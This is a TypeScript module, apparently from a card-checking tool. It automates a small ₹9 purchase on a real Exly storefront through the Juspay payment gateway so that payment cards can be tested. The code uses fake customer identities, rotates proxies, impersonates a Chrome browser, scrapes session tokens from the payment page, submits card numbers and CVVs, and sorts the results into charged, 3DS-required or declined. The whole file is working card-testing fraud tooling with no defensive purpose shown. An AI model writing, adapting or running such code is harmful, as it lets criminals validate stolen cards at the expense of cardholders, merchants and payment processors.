import { randomUUID } from "node:crypto";
import { Impit } from "impit";
import type { GateModule, GateResult } from "@/models/gate";
import { detectCardBrand } from "@/models/card";
import { classifyMessage, responses } from "@/gates/juspay/responses";

const exlyOrigin = "https://manveersinghh.exlyapp.com";
const scoopApi = "https://api.myscoot.in";
const paymentPageOrigin = "https://payments.juspay.in";
const merchantId = "myscoot";
const subDomain = "manveersinghh";
const listingId = "08601d3e-ef94-42c6-836d-3338d649d40e";
const slotUid = "810921d6-1293-40d9-af06-5495e30b2d35";
const userAgent =
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36";
const timeoutMs = 60_000;
const maxSteps = 12;

const exlyStaticHeaders: Record<string, string> = {
  accept: "application/json, text/plain, */*",
  "accept-language": "en-US,en;q=0.9",
  "auth-token": "eyJtZXNzYWdlIjoiSldUIFJ1bGVzISIsImlhdCI6MTQ1OTQ0ODE",
  "cache-control": "no-cache",
  "content-type": "application/json",
  "exly-source": "creator_website",
  "ip-timezone": "Asia/Kolkata",
  origin: exlyOrigin,
  pragma: "no-cache",
  referer: `${exlyOrigin}/`,
  "scoot-origin": "web_app",
  "system-timezone": "Asia/Kolkata",
  "user-timezone": "Asia/Kolkata",
  "sec-ch-ua": '"Google Chrome";v="159", "Not/A)Brand";v="8", "Chromium";v="159"',
  "sec-ch-ua-mobile": "?0",
  "sec-ch-ua-platform": '"Windows"',
  "sec-fetch-dest": "empty",
  "sec-fetch-mode": "cors",
  "sec-fetch-site": "cross-site",
  "user-agent": userAgent,
};

const customerPool: readonly { first: string; last: string; email: string; phone: string }[] = [
  { first: "Rahul", last: "Sarkar", email: "darkcheck@indigobook.com", phone: "6000890771" },
  { first: "Rohan", last: "Mehta", email: "darkcheck@indigobook.com", phone: "6000890771" },
];

function pick<T>(list: readonly T[]): T {
  return list[Math.floor(Math.random() * list.length)] as T;
}

function expMonth(month: number): string {
  return String(month).padStart(2, "0");
}

function expYear2(year: number): string {
  const value = String(year);
  return value.length >= 2 ? value.slice(-2) : value.padStart(2, "0");
}

type HttpResponse = {
  readonly status: number;
  readonly url: string;
  readonly headers: Headers;
  readonly text: () => Promise<string>;
};

type Http = (url: string, init?: RequestInit) => Promise<HttpResponse>;

function createHttp(proxyUrl: string | undefined): Http {
  const client = new Impit({
    browser: "chrome",
    proxyUrl,
    timeout: timeoutMs,
    ignoreTlsErrors: true,
  });
  return async (url, init = {}) => {
    const headers: Record<string, string> = {};
    if (init.headers) {
      for (const [key, value] of new Headers(init.headers).entries()) {
        headers[key] = value;
      }
    }
    const response = await client.fetch(url, {
      method: (init.method ?? "GET") as "GET" | "POST",
      headers,
      body: init.body as string | undefined,
      redirect: init.redirect,
    });
    return {
      status: response.status,
      url: response.url,
      headers: response.headers,
      text: () => response.text(),
    };
  };
}

function asRecord(value: unknown): Record<string, unknown> {
  return value && typeof value === "object" && !Array.isArray(value)
    ? (value as Record<string, unknown>)
    : {};
}

function parseJson(text: string): Record<string, unknown> {
  try {
    return asRecord(JSON.parse(text) as unknown);
  } catch {
    return {};
  }
}

function cleanText(html: string): string {
  return html
    .replace(/<script[\s\S]*?<\/script>/gi, " ")
    .replace(/<style[\s\S]*?<\/style>/gi, " ")
    .replace(/data:image\/[a-z]+;base64,[A-Za-z0-9+/=]+/g, " ")
    .replace(/<[^>]+>/g, " ")
    .replace(/&[a-z#0-9]+;/gi, " ")
    .replace(/\s+/g, " ")
    .trim();
}

function parseHiddenFields(html: string): Map<string, string> {
  const fields = new Map<string, string>();
  for (const match of html.matchAll(/<input[^>]*>/gi)) {
    const tag = match[0];
    const name = tag.match(/name=["']([^"']+)["']/i)?.[1];
    const value = tag.match(/value=["']([^"']*)["']/i)?.[1] ?? "";
    if (name && !fields.has(name)) fields.set(name, value);
  }
  return fields;
}

function findForm(html: string): { action: string; method: string } | undefined {
  const match = html.match(/<form[^>]*action=["']([^"']+)["'][^>]*>/i);
  if (!match?.[1]) return undefined;
  const method = (/method=["']([^"']+)["']/i.exec(match[0])?.[1] ?? "GET").toUpperCase();
  return { action: match[1], method };
}

function resolveUrl(target: string, base: string): string {
  try {
    return new URL(target, base).toString();
  } catch {
    return target;
  }
}

function looksLikeChallenge(html: string, url: string): boolean {
  const lowUrl = url.toLowerCase();
  if (
    lowUrl.includes("cardinalcommerce") ||
    lowUrl.includes("hdfcbankpayments.hdfc.bank.in") ||
    lowUrl.includes("pluralpay.in/web/auth/landing") ||
    lowUrl.includes("methodurl.vcas.visa.com") ||
    lowUrl.includes("pg-transport.phonepe.com") ||
    lowUrl.includes("access-control-server") ||
    lowUrl.includes("stepup")
  ) {
    return true;
  }
  try {
    const host = new URL(lowUrl).hostname;
    if (host.startsWith("acs.") || host.includes(".acs.")) {
      return true;
    }
  } catch {
    void 0;
  }
  if (
    /<form[^>]*action=["'][^"']*(cardinalcommerce|hdfcbankpayments\.hdfc\.bank\.in|methodurl\.vcas\.visa\.com)[^"']*["']/i.test(
      html,
    )
  ) {
    return true;
  }
  if (
    html.includes("PaReq") ||
    html.includes("threeDSMethodData") ||
    html.includes("threeDSServerTransID")
  ) {
    return true;
  }
  const low = html.toLowerCase();
  return (
    low.includes("acs processing") ||
    low.includes("redirecting you to the bank") ||
    low.includes("access-control-server-challenge")
  );
}

function statusUrlResult(url: string): GateResult | undefined {
  try {
    const parsed = new URL(url);
    const low = parsed.href.toLowerCase();
    if (!low.includes("/payments/juspay/status") && !parsed.searchParams.has("status_id")) {
      return undefined;
    }
    const status = (parsed.searchParams.get("status") ?? "").trim().toLowerCase();
    if (!status) return undefined;
    if (
      status === "success" ||
      status === "charged" ||
      status === "authorization_success" ||
      status === "captured"
    ) {
      return responses.charged("Charged ₹9");
    }
    if (
      status === "authorization_failed" ||
      status === "failed" ||
      status === "declined" ||
      status === "authentication_failed" ||
      status === "payment_failed"
    ) {
      return responses.declined("Authorization Failed");
    }
  } catch {
    return undefined;
  }
  return undefined;
}

function responseUrlError(url: string): string | undefined {
  try {
    const params = new URL(url).searchParams;
    for (const key of ["errorMessage", "error_message", "errorDescription", "message"]) {
      const value = params.get(key);
      if (value && value.trim()) return value;
    }
  } catch {
    return undefined;
  }
  return undefined;
}

type Session = {
  readonly orderId: string;
  readonly clientAuthToken: string;
  readonly amount: string;
};

async function login(http: Http): Promise<string> {
  const person = pick(customerPool);
  const customer = {
    full_name: `${person.first} ${person.last}`,
    email: person.email,
    phone: person.phone,
    country: "India",
    country_code: "+91",
  };
  const response = await http(`${scoopApi}/users/exly/multiple/login`, {
    method: "POST",
    headers: exlyStaticHeaders,
    body: JSON.stringify({ customers: [customer], sub_domain: subDomain }),
  });
  const payload = parseJson(await response.text());
  const data = asRecord(payload.data);
  const usernames = Array.isArray(data.usernames) ? data.usernames : [];
  const username = typeof usernames[0] === "string" ? (usernames[0] as string) : "";
  if (!username) {
    throw new Error("Login failed");
  }
  return username;
}

async function initiateOrder(http: Http, username: string): Promise<string> {
  const person = pick(customerPool);
  const customer = {
    full_name: `${person.first} ${person.last}`,
    email: person.email,
    phone: person.phone,
    country: "India",
    country_code: "+91",
  };
  const response = await http(`${scoopApi}/payments/order/initiate`, {
    method: "POST",
    headers: exlyStaticHeaders,
    body: JSON.stringify({
      username,
      customers: [customer],
      session_id: new Date().toISOString(),
      community_listing_id: "",
      thankyou_page_uuid: "",
      utm_details: {
        source: null,
        medium: null,
        campaign: null,
        affiliate: null,
        term: null,
        content: null,
        referer: "https://www.google.com/",
      },
      return_url: `${exlyOrigin}/${listingId}/purchase/thankyou`,
      gateways_supported: ["Razorpay", "Tazapay", "NewJuspay", "Stripe"],
      listing_id: listingId,
      listing_map: { [listingId]: { quantity: 1, slot_uids: [slotUid] } },
      analytics_info: {
        country: "India",
        city: "Bongaigaon",
        state: "Assam",
        source_link: `${exlyOrigin}/${listingId}`,
        referer_group: "https://www.google.com/",
      },
      other_customers: [],
      apply_lto: false,
    }),
  });
  const payload = parseJson(await response.text());
  const data = asRecord(payload.data);
  const order = asRecord(data.order);
  const web = typeof order.web === "string" ? order.web : "";
  if (!web) {
    throw new Error("Order initiate failed");
  }
  return web;
}

async function loadSession(http: Http, payUrl: string): Promise<Session> {
  const page = await http(payUrl, {
    headers: {
      accept: "text/html,application/xhtml+xml",
      "user-agent": userAgent,
      referer: `${exlyOrigin}/`,
    },
  });
  const html = await page.text();
  const embedded = html.match(/window\.ssr_payload=JSON\.parse\(decodeURIComponent\('([^']+)'\)\)/)?.[1];
  if (!embedded) {
    throw new Error("Payment session missing");
  }
  let decoded: string;
  try {
    decoded = decodeURIComponent(embedded);
  } catch {
    throw new Error("Invalid payment session");
  }
  const payload = parseJson(decoded);
  const processPayload = asRecord(asRecord(payload.processPayload).payload);
  const initPayload = asRecord(asRecord(payload.initPayload).payload);
  const clientAuthToken =
    typeof processPayload.clientAuthToken === "string"
      ? processPayload.clientAuthToken
      : typeof initPayload.clientAuthToken === "string"
        ? initPayload.clientAuthToken
        : "";
  const orderId = typeof processPayload.orderId === "string" ? processPayload.orderId : "";
  const amountRaw = processPayload.amount;
  const amount =
    typeof amountRaw === "number" || typeof amountRaw === "string" ? String(amountRaw) : "9.0";
  if (!clientAuthToken || !orderId) {
    throw new Error("Payment token missing");
  }
  return { orderId, clientAuthToken, amount };
}

async function createTransaction(
  http: Http,
  session: Session,
  card: { number: string; cvv: string; month: number; year: number; brand: string },
  sessionId: string,
): Promise<GateResult | string> {
  const metadata = JSON.stringify({
    pp_mode: "RELEASE",
    payment_channel: "WEB",
    microapp: "hyperpay",
  });
  const body = new URLSearchParams({
    save_to_locker: "false",
    redirect_after_payment: "true",
    payment_method_type: "CARD",
    payment_method: (card.brand || "VISA").toUpperCase(),
    payment_channel: "WEB",
    order_id: session.orderId,
    offer_token: "",
    name_on_card: "",
    metadata,
    merchant_id: merchantId,
    format: "json",
    discountedAmount: session.amount,
    client_auth_token: session.clientAuthToken,
    card_security_code: card.cvv,
    card_number: card.number,
    card_exp_year: expYear2(card.year),
    card_exp_month: expMonth(card.month),
    auth_type: "THREE_DS",
    additional_payment_details: "[]",
    add_merchant_return_url: "true",
  });
  const response = await http(`${paymentPageOrigin}/wapi/txns`, {
    method: "POST",
    headers: {
      accept: "*/*",
      "accept-language": "en-US,en;q=0.9",
      "cache-control": "no-cache",
      "content-type": "application/x-www-form-urlencoded",
      origin: paymentPageOrigin,
      pragma: "no-cache",
      "sdk-app-name": "unknown_appname",
      "sdk-client-id": merchantId,
      "sdk-dotp-support": "false",
      "sdk-godel-build-version": "unknown_build",
      "sdk-godel-version": "3.63.0",
      "sdk-mandate-support": "false",
      "sdk-os": "WEB",
      "sdk-ppflow": "paymentpage",
      "sdk-redirection-flow": "true",
      "sdk-tokenisation-support": "false",
      "sdk-user-agent": userAgent,
      "sdk-version-dotp": "4.6.12",
      "sdk-version-ec": "3.18.4",
      "sdk-version-flyer": "2.5.2",
      "sdk-version-hyperos": "1.0.0-hyper-core-web.57",
      "sdk-version-hyperos-config": "72035152531816627-patch-1.73.8",
      "sdk-version-hyperos-tracker": "2.3.0",
      "sdk-version-hyperpay": "4.69.27-release-20241118.0",
      "sdk-version-hyperpay-config": "2.20.1",
      "sdk-version-hyperpay-icons": "2.20.1",
      "sdk-version-hyperpay-strings": "2.20.1",
      "sdk-version-upiintent": "4.18.1",
      "sdk-version-upiintent-config": "2.0.151",
      "sec-ch-ua": '"Google Chrome";v="159", "Not/A)Brand";v="8", "Chromium";v="159"',
      "sec-ch-ua-mobile": "?0",
      "sec-ch-ua-platform": '"Windows"',
      "sec-fetch-dest": "empty",
      "sec-fetch-mode": "cors",
      "sec-fetch-site": "same-origin",
      "user-agent": userAgent,
      "x-idempotency-key": randomUUID(),
      "x-jp-merchant-id": merchantId,
      "x-merchantid": merchantId,
      "x-orderid": session.orderId,
      "x-session-id": sessionId,
    },
    body: body.toString(),
  });
  const text = await response.text();
  if (response.status >= 400) {
    return classifyMessage(text.slice(0, 200) || `HTTP ${response.status}`);
  }
  const payload = parseJson(text);
  const payment = asRecord(payload.payment);
  const authentication = asRecord(payment.authentication);
  const authUrl = typeof authentication.url === "string" ? authentication.url : "";
  if (!authUrl) {
    const status = typeof payload.status === "string" ? payload.status.toLowerCase() : "";
    if (status === "success" || status === "charged" || status === "captured") {
      return responses.charged("Charged ₹9");
    }
    if (status === "failed" || status === "declined") {
      return responses.declined("Card Declined");
    }
    return responses.error("Authentication url missing");
  }
  return authUrl;
}

async function followStart(
  http: Http,
  initialHtml: string,
  initialUrl: string,
  label: string,
): Promise<GateResult> {
  let html = initialHtml;
  let currentUrl = initialUrl;
  for (let step = 0; step < maxSteps; step += 1) {
    const statusResult = statusUrlResult(currentUrl);
    if (statusResult) {
      return statusResult;
    }
    const urlError = responseUrlError(currentUrl);
    if (urlError) {
      return classifyMessage(urlError);
    }
    if (looksLikeChallenge(html, currentUrl)) {
      return responses.approved("3DS Required");
    }
    const form = findForm(html);
    if (!form) {
      const text = cleanText(html).slice(0, 240);
      if (/payment successful|successfully paid|thank you for your payment|order placed/i.test(text)) {
        return responses.charged(label);
      }
      const classified = classifyMessage(text);
      if (classified.status !== "error") {
        return classified;
      }
      return responses.declined("Card Declined");
    }
    const action = resolveUrl(form.action, currentUrl);
    if (looksLikeChallenge("", action)) {
      return responses.approved("3DS Required");
    }
    const fields = parseHiddenFields(html);
    const isPost = form.method === "POST";
    const submitted = await http(action, {
      method: isPost ? "POST" : "GET",
      redirect: "manual",
      headers: {
        accept: "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "accept-language": "en-US,en;q=0.9",
        ...(isPost ? { "content-type": "application/x-www-form-urlencoded" } : {}),
        referer: currentUrl,
        "upgrade-insecure-requests": "1",
        "user-agent": userAgent,
      },
      body: isPost ? new URLSearchParams(fields).toString() : undefined,
    });
    const location = submitted.headers.get("location");
    const bodyHtml = await submitted.text();
    if (location) {
      const next = resolveUrl(location, action);
      const statusNext = statusUrlResult(next);
      if (statusNext) {
        return statusNext;
      }
      const followed = await http(next, {
        redirect: "manual",
        headers: {
          accept: "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
          "accept-language": "en-US,en;q=0.9",
          referer: action,
          "user-agent": userAgent,
        },
      });
      const nextLocation = followed.headers.get("location");
      currentUrl = nextLocation ? resolveUrl(nextLocation, next) : followed.url || next;
      html = await followed.text();
      continue;
    }
    html = bodyHtml;
    currentUrl = action;
  }
  return responses.error("Too many redirect steps");
}

export const gate: GateModule = {
  command: "jsp",
  category: "charge",
  async check({ card, parsedProxy }) {
    const http = createHttp(parsedProxy?.url);
    const label = "Charged ₹9";
    try {
      const username = await login(http);
      const payUrl = await initiateOrder(http, username);
      const session = await loadSession(http, payUrl);
      const sessionId = `01a2ad${randomUUID().replace(/-/g, "").slice(0, 24)}`;
      const brand = detectCardBrand(card.number) ?? "visa";
      const transaction = await createTransaction(
        http,
        session,
        { number: card.number, cvv: card.cvv, month: card.month, year: card.year, brand },
        sessionId,
      );
      if (typeof transaction !== "string") {
        return transaction;
      }
      const started = await http(transaction, {
        headers: {
          accept:
            "text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8",
          "accept-language": "en-US,en;q=0.9",
          referer: `${paymentPageOrigin}/`,
          "user-agent": userAgent,
        },
        redirect: "manual",
      });
      const location = started.headers.get("location");
      const startUrl = location ? resolveUrl(location, transaction) : started.url || transaction;
      if (location) {
        const statusNext = statusUrlResult(startUrl);
        if (statusNext) {
          return statusNext;
        }
      }
      return await followStart(http, await started.text(), startUrl, label);
    } catch (error) {
      const message = error instanceof Error ? error.message : "Gate request failed";
      return responses.error(message);
    }
  },
};